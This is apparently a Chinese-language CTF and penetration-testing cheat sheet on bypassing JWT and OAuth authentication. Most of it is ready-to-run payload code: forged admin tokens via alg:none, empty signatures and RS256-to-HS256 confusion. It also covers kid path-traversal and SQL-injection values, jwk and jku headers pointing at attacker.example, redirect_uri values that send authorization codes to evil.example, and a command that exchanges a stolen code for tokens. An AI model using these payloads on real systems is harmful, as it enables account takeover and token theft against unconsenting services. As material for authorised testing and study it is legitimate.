---
id: jwt-and-oauth-attack-checklist
title: "JWT 与 OAuth 认证绕过查表：alg 混淆、kid/jku 注入与 redirect_uri"
category: 01-Web
subcategory: auth
granularity: payload
summary: "JWT 算法混淆、kid/jku/jwk 注入与 OAuth redirect_uri 绕过查表。"
prerequisites:
  - "目标使用 JWT/JWS 或 OAuth 2.0/OIDC；能观察登录跳转、回调 Location 与令牌声明。"
  - "JWT：服务端按令牌头部 alg 验签，或接受多算法；可取得 RSA 公钥（PEM/DER/JWKS）。"
  - "OAuth：redirect_uri 采用前缀、通配或开放跳转校验；授权码能进入客户端回调。"
  - "测试域名、客户端与账号均使用授权靶场自有资产，攻击者域名只作占位。"
reliability: medium
tags: [jwt, alg-none, alg-confusion, rs256-to-hs256, kid-injection, jku, jwk, oauth, oauth2, redirect-uri, node-jsonwebtoken, pyjwt, cve-2015-9235, cve-2016-5431, cve-2018-0114, cve-2019-7644, cve-2020-28042, account-takeover, bypass]
sources:
  - "D:/MyMarkdown/CTF-Resources/PayloadsAllTheThings/JSON Web Token/README.md"
  - "D:/MyMarkdown/CTF-Resources/PayloadsAllTheThings/OAuth Misconfiguration/README.md"
  - "D:/Workspace/ctf/ctf-skills/ctf-web/auth-jwt.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

JWS 紧凑格式固定为 `base64url(header).base64url(payload).base64url(signature)`；先解头部与载荷，沿用原签名提交一次作为基线，再逐项改参并比对状态码、响应体与 `Set-Cookie`。

| 攻击面 | 触发判据 | 版本/边界 |
|---|---|---|
| `alg:none`（CVE-2015-9235） | 头部改成 `none/None/NONE/nOnE`，末段签名为空后通过 | 验签库接受无签名算法；PyJWT 等通常默认禁 `none` |
| 空签名（CVE-2020-28042） | 头部仍是 `HS256`，仅把第三段留空，服务端放行 | 校验逻辑漏掉签名存在性判断，和 `alg:none` 是两条分支 |
| RS256→HS256（CVE-2016-5431） | 服务端预期 RSA，收到 HS256 时把 RSA 公钥当 HMAC 密钥 | 多算法共用同一密钥材料；HMAC 输入是公钥**原始字节** |
| 嵌入 `jwk`（CVE-2018-0114） | 头部带攻击者公钥，库用该公钥验签且不查服务端密钥库 | 旧版 node-jose < 0.11.0；仅按头部选定信任根时成立 |
| `jku` 注入 | 服务端主动请求头部 URL 的 JWKS，并以其中 `kid` 匹配 attacker key | 无域名/路径白名单，或白名单可被开放重定向绕过；需要出网 |
| `kid` 注入 | `kid` 进入文件路径、SQL 或命令拼接；改为 `../../dev/null` 后可用空 key 签 HS256 | 本地样例：`/root/res/keys/secret.key`、`http://localhost:7070/privKey.key` |
| 错误回显签名（CVE-2019-7644） | 发错签名，响应中出现 `Invalid signature. Expected ...` | 验签异常直接拼出正确签名；直接取回放行值 |
| OAuth `redirect_uri` 放宽 | 回调参数换成同前缀域、开放跳转或 `data:`，授权码/令牌落到攻击者位置 | 白名单按前缀、域名后缀或整域；需实际返回 302 Location |
| OAuth `state`/授权码复用 | 去掉或重放 `state`；同一 `code` 换出两套令牌；回调未绑定当前登录态 | 回调未做 CSRF 绑定；RFC 6749 要求 code 单次使用 |

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

- **算法选择权**：JWT 头部只是攻击者可写输入。只有验签端把 `alg` 当权威、且允许服务端未预期的算法时，`none` 或混淆才会命中的。
- **空签名边界**：`alg:none` 要求三段结构且末段为空；`HS256` 空签名（CVE-2020-28042）要求库接受长度为零的 HMAC。两者分别试探，观察 401、200 还是 500。
- **公钥字节必须完全一致**：HS256 验签把公钥文件按原始字节做 HMAC key。PEM 的换行数、末尾换行、DER 编码、整份证书与 `SubjectPublicKeyInfo` 会得到不同签名；逐种试，直到与目标验签器的 key 表示一致。
- **`kid` 是选择器，不是信任根**：只有 `kid` 被拼进路径/查询/命令，才会产生路径遍历、SQLi 或命令注入。读 `/dev/null` 得空 key；读 `/proc/sys/kernel/randomize_va_space` 得可预测内容（常见为 `2`，换行按实现核实）。SQL 注入回显的 key 需与 SQL 列类型/括号匹配。
- **`jku`/`jwk` 需要两条链都成立**：服务端必须真的取头部指定的 key，且最终用该 key 验签（不是取回后只比对摘要）。`jku` 还要确认出网、HTTPS 校验、允许的 `kid` 与 JWKS 结构；优先级从“同域白名单绕过/302 跳转”开始核实。
- **OAuth 授权码不是令牌**：拿到 `code` 后仍需交换。交换请求要带原 `client_id`、原 `redirect_uri`，机密客户端还需 `client_secret`；PKCE 开启时还需受害会话的 `code_verifier`。先确认是“账号接管/登录 CSRF”还是“令牌窃取”，不要停在 302。
- **`state` 与绑定**：登录 CSRF 通过受害者浏览器完成授权，将受害者身份绑到攻击者账号；强制 OAuth 档案关联利用的是回调缺少 CSRF 绑定。`state` 不复用、不落 URL Referer、回调校验同一个浏览器会话，才会挡住该链。
- **开放跳转要求同一授权服务器接受的 redirect_uri**：`https://APP/cb?next=https://evil` 只有在 APP 登录页存在开放跳转且 AS 白名单只校验 APP 域名时才成立。前缀/后缀误匹配同理，必须看到 AS 302 到攻击者域并带 `code`/`access_token`。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

### 1) 基线与 `alg:none`/空签名

```python
import base64, json
enc = lambda o: base64.urlsafe_b64encode(
    json.dumps(o, separators=(",", ":")).encode()).rstrip(b"=").decode()
claims = {"sub": "admin", "role": "admin", "exp": 4102444800}

for alg in ("none", "None", "NONE", "nOnE"):       # 默认禁用 none 时逐大小写试
    print("NONE", enc({"alg": alg, "typ": "JWT"}) + "." + enc(claims) + ".")
print("NULLSIG", enc({"alg": "HS256", "typ": "JWT"}) + "." + enc(claims) + ".")
```

```bash
# 基线：先用自己的合法令牌请求，确认被保护端点与失败状态
curl -s -o /tmp/jwt.base -w '%{http_code}\n' \
  -H "Authorization: Bearer $ATTACKER_TOKEN" "$TARGET/protected"
# 把生成结果替换到 $TOKEN，比较 200/401/500 与 Set-Cookie；不要只看响应长度
curl -si -H "Authorization: Bearer $TOKEN" "$TARGET/protected" | head -n 20
```

### 2) RS256→HS256：公钥当 HMAC key

```bash
openssl s_client -connect "$TARGET:443" </dev/null 2>/dev/null \
  | openssl x509 -pubkey -noout > pub.pem                 # 证书公钥
curl -s "https://$TARGET/.well-known/jwks.json" -o jwks.json
openssl pkey -pubin -in pub.pem -outform DER -out pub.der # 供验签端可能读取的 DER 形态
```

```python
import base64, hashlib, hmac, json
from pathlib import Path
enc = lambda b: base64.urlsafe_b64encode(b).rstrip(b"=").decode()
header = enc(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
payload = enc(json.dumps({"sub": "admin", "role": "admin"}, separators=(",", ":")).encode())
msg = f"{header}.{payload}".encode()
pem = Path("pub.pem").read_bytes()
candidates = {
    "pem": pem, "pem_no_trailing_nl": pem.rstrip(b"\n"),
    "der": Path("pub.der").read_bytes(),
    "b64_pem": base64.b64encode(pem),
}
for name, key in candidates.items():
    sig = enc(hmac.new(key, msg, hashlib.sha256).digest())
    print(name, f"{header}.{payload}.{sig}")
```

```bash
# ticarpi/jwt_tool 的现成入口（需要公钥文件）
python3 jwt_tool.py "$JWT" -X k -pk pub.pem
```

### 3) `kid`、`jku`、`jwk`

```bash
# kid 路径遍历：/dev/null 当空 key；readable 文件当可预测 key
python3 jwt_tool.py "$JWT" -I -hc kid -hv "../../../../dev/null" -S hs256 -p ""
python3 jwt_tool.py "$JWT" -I -hc kid -hv "/proc/sys/kernel/randomize_va_space" -S hs256 -p "2"
python3 jwt_tool.py "$JWT" -I -hc kid -hv "' UNION SELECT 'known-secret'-- -" -S hs256 -p "known-secret"
```

```python
import base64, json, jwt
from cryptography.hazmat.primitives.asymmetric import rsa
b64u = lambda n: base64.urlsafe_b64encode(
    n.to_bytes((n.bit_length() + 7) // 8, "big")).rstrip(b"=").decode()
priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
pub = priv.public_key().public_numbers()
jwk = {"kty": "RSA", "kid": "attacker-1", "use": "sig", "alg": "RS256",
       "n": b64u(pub.n), "e": b64u(pub.e)}
claims = {"sub": "admin", "role": "admin"}
# 嵌入 jwk：仅旧 node-jose 直信 jwk 时有效
print(jwt.encode(claims, priv, algorithm="RS256", headers={"jwk": jwk}))
# jku：另起 HTTP 服务，把 {"keys": [jwk]} 放到 JKU，并让 kid 匹配
JKU = "https://attacker.example/jwks.json"
print(jwt.encode(claims, priv, algorithm="RS256",
                 headers={"jku": JKU, "kid": jwk["kid"]}))
```

### 4) OAuth `redirect_uri` 候选与验证

```text
https://APP/oauth/authorize?client_id=CLIENT&response_type=code&scope=openid&state=x
  &redirect_uri=https%3A%2F%2FAPP.evil.example%2Fcb
https://APP/oauth/authorize?...&redirect_uri=https%3A%2F%2Fevil.example%2F%3Fnext%3Dhttps%3A%2F%2FAPP%2Fcb
https://APP/admin/oauth/authorize?...&scope=a&redirect_uri=https%3A%2F%2Fevil.example%2F
https://APP/oauth/v1/authorize?...&redirect_uri=data%3Atext%2Fhtml%2C%3Cscript%3Ealert(1)%3C%2Fscript%3E&state=%3Cscript%3Ealert(1)%3C%2Fscript%3E
```

```bash
# 不跟随跳转，只看授权服务器是否把 code/token 发到非白名单域
curl -si --max-redirs 0 "https://APP/oauth/authorize?client_id=CLIENT&response_type=code&scope=openid&state=$STATE&redirect_uri=$REDIRECT_URI" \
  | grep -iE '^HTTP/|^location:|^set-cookie:'
# 第二次请求：把捕获的 code 换令牌，redirect_uri 保持与授权请求逐字节一致
curl -s -X POST "https://APP/oauth/token" \
  -d "grant_type=authorization_code&code=$CODE&redirect_uri=$REDIRECT_URI&client_id=CLIENT&client_secret=$CLIENT_SECRET"
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 症状 | 根因 | 直接修法 |
|---|---|---|
| `none`/空签名返回 401 | 库强制算法白名单，或仅 JSON 解析没有验签路径 | 转 RS→HS256、`kid` 或 `jku`；先确认服务端实际使用的算法配置，不把 401 当“没有漏洞” |
| HS256 验签失败 | 公钥字节形态错（换行、DER、证书 vs SPKI、JWK n/e） | 同时生成 PEM、去尾换行 PEM、DER、base64 PEM 四种候选；用已知合法令牌反推验签 key 形态 |
| `kid` 读文件未命中 | 路径前缀/后缀被追加、进程无读权限、JSON 解析后 key 类型不符 | 换 `../../../../dev/null` 与可读小文件；确认相对路径起点；读文件值后按实际换行/编码签名 |
| `jku` 未收到请求 | 出网被挡、URL 校验只允许同域、JWKS 未带匹配 `kid`、证书校验失败 | 先用同域可控路径/跳转验证抓取链；确保返回 `application/json` 且 `keys[].kid` 与头部一致；在目标可达域名上托管 |
| OAuth 302 返回错误页或回原域 | 参数被严格精确匹配；`scope` 非法被先拒；需要 `state`/PKCE；客户端为机密类型 | 逐项只改一个参数；先跑合法回调做基线；保持 `redirect_uri` 在授权与换票两次请求中完全一致 |
| 拿到 `code` 之后没有会话/令牌 | 只截获了 code，没有换票；换票需 client_secret 或 PKCE verifier；code 已被消费或过期 | 区分授权码窃取、登录 CSRF、账号接管；检查 `code` 一次性和 PKCE 配置，必要时改测受害者浏览器内的回调绑定 |
